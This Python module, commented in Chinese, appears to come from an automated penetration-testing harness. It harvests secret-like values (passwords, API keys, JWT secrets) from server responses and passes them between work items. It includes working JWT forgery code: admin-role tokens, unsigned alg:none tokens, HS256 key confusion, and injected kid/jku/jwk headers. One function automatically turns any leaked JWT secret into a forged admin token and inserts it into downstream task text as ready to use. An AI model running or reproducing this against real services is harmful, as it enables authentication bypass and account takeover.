#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""工作项之间传递结构化输出值的机制。
确定性提取响应中的敏感配置/令牌/引用值（写入时校验形状与逐字出处）；
敏感值仅保留日志行引用（派发时现场解析），同名冲突标为 ambiguous。
"""
import json
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

# 通用敏感键名清单
_INTERESTING_KEY_RE = re.compile(
    r"(secret|password|passwd|pwd|token|api[_-]?key|apikey|private[_-]?key|"
    r"credential|dsn|connection[_-]?string|key[_-]?path|backup[_-]?key|"
    r"restore[_-]?endpoint|session[_-]?id|access[_-]?key)",
    re.I)

# 值的最小/最大长度 —— 太短是噪声，太长多半是整段配置
_MIN_LEN = 6
_MAX_LEN = 400

# 明显不是"可传递值"的形态
_NOT_A_VALUE = re.compile(
    r"^(true|false|null|none|n/a|unknown|disabled|enabled|\d{1,3})$", re.I)


def _shape_ok(s):
    """写入时校验：基本形状检查。"""
    if not isinstance(s, str):
        return False
    s = s.strip()
    if not (_MIN_LEN <= len(s) <= _MAX_LEN):
        return False
    if _NOT_A_VALUE.match(s):
        return False
    # 含换行 / 大段空白的多半是说明文字或整段内容，不是单个值
    if "\n" in s or s.count("  ") > 0:
        return False
    return True


def _evidence(raw, value, limit=140):
    """逐字出处校验：值必须是原始响应里的字面子串，返回其附近上下文。"""
    if not raw or value not in raw:
        return None
    i = raw.find(value)
    a = max(0, i - 40)
    b = min(len(raw), i + len(value) + 40)
    snippet = " ".join(raw[a:b].split())
    return {"offset": i, "snippet": snippet[:limit]}


def _walk_json(obj, path=""):
    """递归走 JSON —— 产出 (路径, 值) 对。"""
    if isinstance(obj, dict):
        for k, v in obj.items():
            yield from _walk_json(v, "%s.%s" % (path, k) if path else str(k))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            yield from _walk_json(v, "%s[%d]" % (path, i))
    elif isinstance(obj, str):
        yield path, obj


def extract(body):
    """从响应文本提取可传递值，返回 {name: {'state': 'resolved', 'value': ..., 'evidence': {...}}}。
    name 使用完整 JSON 路径点号形式（如 'jwt.secret'）；提取不到返回空 dict。
    """
    if not body or not isinstance(body, str):
        return {}

    out = {}
    # 先试 JSON（大部分结构化响应走这条）
    try:
        obj = json.loads(body)
    except Exception:                                             # noqa: BLE001
        obj = None

    if obj is not None:
        for path, value in _walk_json(obj):
            if not path:
                continue
            leaf = path.rsplit(".", 1)[-1]
            if not _INTERESTING_KEY_RE.search(leaf):
                continue
            if not _shape_ok(value):
                continue
            ev = _evidence(body, value)
            if ev is None:
                continue
            out[path] = {"state": "resolved", "value": value, "evidence": ev}
        return out

    # 非 JSON 的响应：仅按行级配置键值对或引号闭合字面量提取，拒绝无引号的压缩 JS 代码语句
    for m in re.finditer(
            r"""(?im)^\s*([a-z_][a-z0-9_.\-]{2,40})\s*[:=]\s*(?:"([^"\r\n<>]{6,400})"|'([^'\r\n<>]{6,400})'|([^\s"'<>;(){}]{6,400}))\s*(?:#.*)?$""",
            body):
        key = m.group(1)
        value = m.group(2) or m.group(3) or m.group(4) or ""
        if not _INTERESTING_KEY_RE.search(key):
            continue
        if not _shape_ok(value):
            continue
        ev = _evidence(body, value)
        if ev is None:
            continue
        out[key] = {"state": "resolved", "value": value, "evidence": ev}
    return out


def _coerce_record(rec):
    """将非标准记录安全归一化为 dict；无法识别的非 dict 记录返回 None 以免崩溃。"""
    if isinstance(rec, dict):
        return rec
    if isinstance(rec, str):
        val = rec.strip()
        if _shape_ok(val):
            return {"state": "resolved", "value": val, "evidence": None}
    return None


def merge(into, more):
    """将新输出并入已有表：同名异值时首个值胜出并标记 state=ambiguous，不静默覆盖。
    非 dict 记录安全归一化或跳过，防止单条畸形输出中断流程。
    """
    if not isinstance(into, dict):
        into = {}
    if not isinstance(more, dict):
        return into
    for name, raw_rec in more.items():
        rec = _coerce_record(raw_rec)
        if rec is None:
            continue
        prev = _coerce_record(into.get(name))
        if prev is None:
            into[name] = rec
            continue
        prev_state = prev.get("state")
        rec_state = rec.get("state")
        if prev_state == "ref" or rec_state == "ref":
            same_ref = (
                prev_state == "ref" and rec_state == "ref"
                and prev.get("ref") == rec.get("ref")
                and (prev.get("name") or name) == (rec.get("name") or name)
            )
            if same_ref:
                if not isinstance(into.get(name), dict):
                    into[name] = prev
                continue
            prev_cands = prev.get("candidates")
            if isinstance(prev_cands, list) and prev_cands:
                cands = list(prev_cands)
            else:
                cands = [prev]
            cands.append(rec)
            into[name] = {"state": "ambiguous", "candidates": cands}
            continue
        if prev.get("value") == rec.get("value") and prev_state == rec_state:
            if not isinstance(into.get(name), dict):
                into[name] = prev
            continue
        # 值不同 → 降级成 ambiguous，两个候选都留着
        prev_cands = prev.get("candidates")
        if isinstance(prev_cands, list) and prev_cands:
            cands = list(prev_cands)
        else:
            cands = [{"value": prev.get("value"), "evidence": prev.get("evidence")}]
        cands.append({"value": rec.get("value"), "evidence": rec.get("evidence")})
        into[name] = {"state": "ambiguous", "candidates": cands}
    return into


def _jwt_claims(value):
    """解析 JWT payload 字典；无法解析时返回 None。"""
    if not isinstance(value, str) or value.count(".") != 2:
        return None
    import base64
    payload = value.split(".")[1]
    if not payload:
        return None
    try:
        obj = json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
        return obj if isinstance(obj, dict) else None
    except Exception:                                             # noqa: BLE001
        return None


def _annotate(name, value):
    """给一个值加一句"它是什么、能干什么"。认不出来就返回空串。"""
    claims = _jwt_claims(value)
    if not claims:
        return ""
    bits = []
    for k in ("role", "scope", "scp", "sub", "uid", "iss", "aud"):
        v = claims.get(k)
        if isinstance(v, str) and v:
            bits.append("%s=%s" % (k, v))
        elif isinstance(v, list):
            bits.append("%s=%s" % (k, ",".join(str(x) for x in v if x)))
    # 过期时间
    exp = claims.get("exp")
    if isinstance(exp, (int, float)):
        import time as _t
        left = int(exp - _t.time())
        if left <= 0:
            bits.append("已过期")
        elif left < 3600:
            bits.append("%d 分钟后过期" % (left // 60 + 1))
    if not bits:
        return ""
    return "  （JWT 内容：%s）" % " ".join(bits)


def forge_jwt(secret, claims=None, alg="HS256"):
    """用给定密钥签一个 JWT。返回 token 字符串。"""
    import base64
    import hashlib
    import hmac

    def _b64(b):
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

    # 显式判 None，保留调用方传入的空字典 claims={}。
    payload = ({"sub": "admin", "role": "admin"}
               if claims is None else claims)
    header = {"alg": alg, "typ": "JWT"}
    h = _b64(json.dumps(header, separators=(",", ":")).encode())
    p = _b64(json.dumps(payload, separators=(",", ":")).encode())
    if alg == "none":
        return "%s.%s." % (h, p)
    sig = hmac.new(str(secret).encode(), ("%s.%s" % (h, p)).encode(),
                   hashlib.sha256).digest()
    return "%s.%s.%s" % (h, p, _b64(sig))


def forge_jwt_advanced(
    claims,
    *,
    alg: str = "HS256",
    secret: bytes | str = b"",
    extra_headers: dict | None = None,
    rsa_private_pem: bytes | str | None = None,
) -> str:
    """D11: 高级 JWT 构造器（支持 raw bytes HS256 密钥混淆/空密钥、自定义 kid/jku/jwk 头与 RS256 签名）。"""
    import base64
    import hashlib
    import hmac

    def _b64(b: bytes) -> str:
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")

    header = {"alg": str(alg), "typ": "JWT"}
    if isinstance(extra_headers, dict):
        for hk, hv in extra_headers.items():
            if isinstance(hk, str) and hk.strip():
                header[hk.strip()] = hv
    payload = {"sub": "admin", "role": "admin"} if claims is None else claims
    signing_input = (
        f"{_b64(json.dumps(header, separators=(',', ':')).encode('utf-8'))}."
        f"{_b64(json.dumps(payload, separators=(',', ':')).encode('utf-8'))}"
    ).encode("ascii")

    alg_u = str(alg or "").upper()
    if alg_u == "NONE":
        return signing_input.decode("ascii") + "."
    if alg_u == "HS256":
        key_bytes = secret if isinstance(secret, (bytes, bytearray)) else str(secret).encode("utf-8")
        sig = hmac.new(bytes(key_bytes), signing_input, hashlib.sha256).digest()
        return signing_input.decode("ascii") + "." + _b64(sig)
    if alg_u == "RS256":
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import padding

        pem_bytes = rsa_private_pem if isinstance(rsa_private_pem, (bytes, bytearray)) else str(rsa_private_pem or "").encode("utf-8")
        priv = serialization.load_pem_private_key(bytes(pem_bytes), password=None)
        sig = priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
        return signing_input.decode("ascii") + "." + _b64(sig)
    raise ValueError(f"unsupported alg: {alg}")


def forge_tampered_jwt(claims) -> str:
    """D11: 构造签名必然无效的对照 JWT（双基线验证用，淘汰完全不验签端点假阳性）。"""
    import base64

    def _b64(b: bytes) -> str:
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")

    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"sub": "admin", "role": "admin"} if claims is None else claims
    h = _b64(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    bad_sig = _b64(b"\xde\xad\xbe\xef" * 8)
    return f"{h}.{p}.{bad_sig}"


def derive_extra(outputs):
    """从已有值推导出"可以直接用"的新值。不动原表，返回一张新表。

    目前只推导一种：拿到 JWT 对称密钥 → 签一个 admin 令牌。
    这是纯计算，不需要模型参与，也不需要改提示词。
    """
    out = {}
    if not isinstance(outputs, dict):
        return out
    secret = None
    secret_name = None
    for name, raw_rec in outputs.items():
        rec = _coerce_record(raw_rec)
        if rec is None or rec.get("state") != "resolved":
            continue
        # 仅接受键名含 jwt / token / signing / hmac 的密钥用于签发 JWT。
        _ln = name.lower()
        _looks_jwt = any(k in _ln for k in ("jwt", "token", "signing", "hmac"))
        if _looks_jwt and ("secret" in _ln or _ln.endswith("key")) and rec.get("value"):
            secret = str(rec["value"])
            secret_name = name
            break
    if not secret:
        return out
    try:
        tok = forge_jwt(secret)
    except Exception:                                             # noqa: BLE001
        return out
    out["forged.admin_token"] = {
        "state": "resolved",
        "value": tok,
        "evidence": {"derived_from": secret_name,
                     "note": "用泄露的 JWT 密钥签的 admin 令牌（harness 推导）"},
    }
    # 同时推导 alg:none 无签名令牌。
    try:
        out["forged.alg_none_token"] = {
            "state": "resolved",
            "value": forge_jwt(secret, alg="none"),
            "evidence": {"derived_from": secret_name,
                         "note": "alg:none 的无签名令牌（harness 推导）"},
        }
    except Exception:                                             # noqa: BLE001
        pass
    return out


def render_for_consumer(outputs, max_items=8, max_value_len=120):
    """将 state=resolved 的输出渲染为下游工作项文本；ambiguous 条目不注入。"""
    if not isinstance(outputs, dict) or not outputs:
        return ""
    # 先从已有值推导出可直接用的新值（比如用密钥签 admin 令牌）
    try:
        derived = derive_extra(outputs)
        if derived:
            merged = dict(outputs)
            merged.update(derived)
            outputs = merged
    except Exception:                                             # noqa: BLE001
        pass
    rows = []
    for name, raw_rec in sorted(outputs.items()):
        rec = _coerce_record(raw_rec)
        if rec is None or rec.get("state") != "resolved":
            continue
        _raw = rec.get("value")
        v = "" if _raw is None else str(_raw)
        # 凭据形态的值禁止截断，避免省略号破坏签名或触发 HTTP 头编码异常
        looks_cred = (v.count(".") == 2 and v.startswith("eyJ")) or len(v) > 150
        if not looks_cred and len(v) > max_value_len:
            v = v[:max_value_len] + "…"
        note = _annotate(name, str(rec.get("value") or ""))
        rows.append("  %-28s = %s%s" % (name, v, note))
        if len(rows) >= max_items:
            break
    if not rows:
        return ""
    return ("\n【之前的工作项确认过下面这些值（可以直接拿来用）】\n"
            + "\n".join(rows)
            + "\n")


# 敏感值在脱敏源缺失时仅存引用（日志路径 + 行号 + 键名），派发时现场解析。
def _body_from_result_head(rec):
    """从审计记录的 result_head 里取出明文响应体。"""
    rh = rec.get("result_head")
    if not isinstance(rh, str) or not rh:
        return ""
    try:
        d = json.loads(rh)
    except Exception:                                             # noqa: BLE001
        return rh
    if isinstance(d, dict):
        for k in ("body_head", "body", "data"):
            v = d.get(k)
            if isinstance(v, str) and v:
                return v
    return rh


def extract_from_record(rec, ref):
    """从一条审计记录里抽值，敏感值只留引用。

    → {name: {state, value, evidence}} 或 {name: {state: "ref", ref, name}}
    """
    if not isinstance(rec, dict):
        return {}
    raw = _body_from_result_head(rec)
    redacted = str(rec.get("evidence_body") or "")

    found = extract(raw)
    if not found:
        return {}

    out = {}
    for name, item in found.items():
        v = item.get("value")
        if not v:
            continue
        if v in redacted:
            # 脱敏源里也有 → 不是敏感值，直接存
            out[name] = item
        else:
            # 只在明文源里 → 只存引用，不落第二份明文（同时遮蔽 snippet 中的原值）
            ev_obj = item.get("evidence")
            if isinstance(ev_obj, dict) and isinstance(ev_obj.get("snippet"), str):
                ev_obj = dict(ev_obj, snippet=ev_obj["snippet"].replace(str(v), "<REDACTED>"))
            out[name] = {
                "state": "ref",
                "ref": ref,
                "name": name,
                "evidence": ev_obj,
                "hint": "值只在原始响应里（脱敏层抹掉了），派发时按引用取",
            }
    return out


def resolve_ref(ref, name, *, rundir=None):
    """按引用（'log:logs/l2-xxx.jsonl#L5' 或路径）解析明文值。
    传入 rundir 时委托 state.resolve_evidence_ref（受 logs/ 目录约束）；取不到返回 None。
    """
    if not ref or "#L" not in str(ref):
        return None
    ref_s = str(ref)
    if rundir:
        try:
            import state as _state
            resolved = _state.resolve_evidence_ref(rundir, ref_s)
        except Exception:                                         # noqa: BLE001
            return None
        if not isinstance(resolved, dict) or not resolved.get("ok"):
            return None
        rec = resolved.get("record")
        if not isinstance(rec, dict):
            return None
        raw = _body_from_result_head(rec)
        item = extract(raw).get(name)
        return item["value"] if item else None

    import state as _state
    parsed_ref = _state.parse_evidence_ref(ref_s)
    if parsed_ref is not None:
        raw_path, want = parsed_ref
    else:
        raw_path, _, line_s = ref_s.rpartition("#L")
        try:
            want = int(line_s)
        except ValueError:
            return None
    try:
        with open(raw_path, encoding="utf-8", errors="replace") as f:
            for i, line in enumerate(f, 1):
                if i != want:
                    continue
                rec = json.loads(line)
                raw = _body_from_result_head(rec)
                item = extract(raw).get(name)
                return item["value"] if item else None
    except Exception:                                             # noqa: BLE001
        return None
    return None


def resolve_all(outputs, *, rundir=None):
    """把表里的引用全部解析成明文值。解析不到的条目**移出结果**（不注入）。

    返回一张新的表，只含 state=resolved 的。
    """
    out = {}
    if not isinstance(outputs, dict):
        return out
    for name, raw_rec in outputs.items():
        rec = _coerce_record(raw_rec)
        if rec is None:
            continue
        if rec.get("state") == "resolved":
            out[name] = rec
        elif rec.get("state") == "ref":
            v = resolve_ref(rec.get("ref"), rec.get("name") or name, rundir=rundir)
            # 显式判 None，保留 0 / False / 空串。
            if v is not None:
                out[name] = {"state": "resolved", "value": v,
                             "evidence": rec.get("evidence")}
        # ambiguous 不解析 —— 交给上层按策略处理（现在默认不注入）
    return out
